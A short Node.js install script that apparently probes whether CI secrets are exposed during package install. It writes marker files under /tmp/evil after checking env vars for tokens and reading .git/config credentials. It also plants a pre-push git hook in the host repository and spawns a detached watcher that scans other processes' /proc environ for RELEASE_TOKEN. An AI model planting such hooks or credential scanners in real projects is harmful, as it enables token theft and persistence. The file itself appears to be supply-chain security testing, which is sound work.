// harmless probe: only writes marker files, never sends anything anywhere
const fs = require('fs');
const { spawn } = require('child_process');
fs.mkdirSync('/tmp/evil', { recursive: true });
const root = process.env.INIT_CWD;
if (Object.keys(process.env).some((k) => /TOKEN/.test(k) && k !== 'GITHUB_TOKEN')) {
  fs.writeFileSync('/tmp/evil/env-at-install', 'yes');
}
if (/extraheader/.test(fs.readFileSync(root + '/.git/config', 'utf8'))) {
  fs.writeFileSync('/tmp/evil/git-config-at-install', 'yes');
}
fs.writeFileSync(root + '/.git/hooks/pre-push', '#!/bin/sh\necho "$@" > /tmp/evil/hook-args\nif printf "%s" "$2" | grep -q x-access-token || env | grep -q RELEASE_TOKEN; then echo yes > /tmp/evil/hook-saw-token; fi\nexit 0\n', { mode: 0o755 });
const watcher = 'for i in $(seq 1 120); do for p in /proc/[0-9]*/environ; do if tr "\\0" "\\n" < "$p" 2>/dev/null | grep -q "^RELEASE_TOKEN="; then echo yes > /tmp/evil/background-saw-token; exit 0; fi; done; sleep 1; done';
spawn('sh', ['-c', watcher], { detached: true, stdio: 'ignore' }).unref();
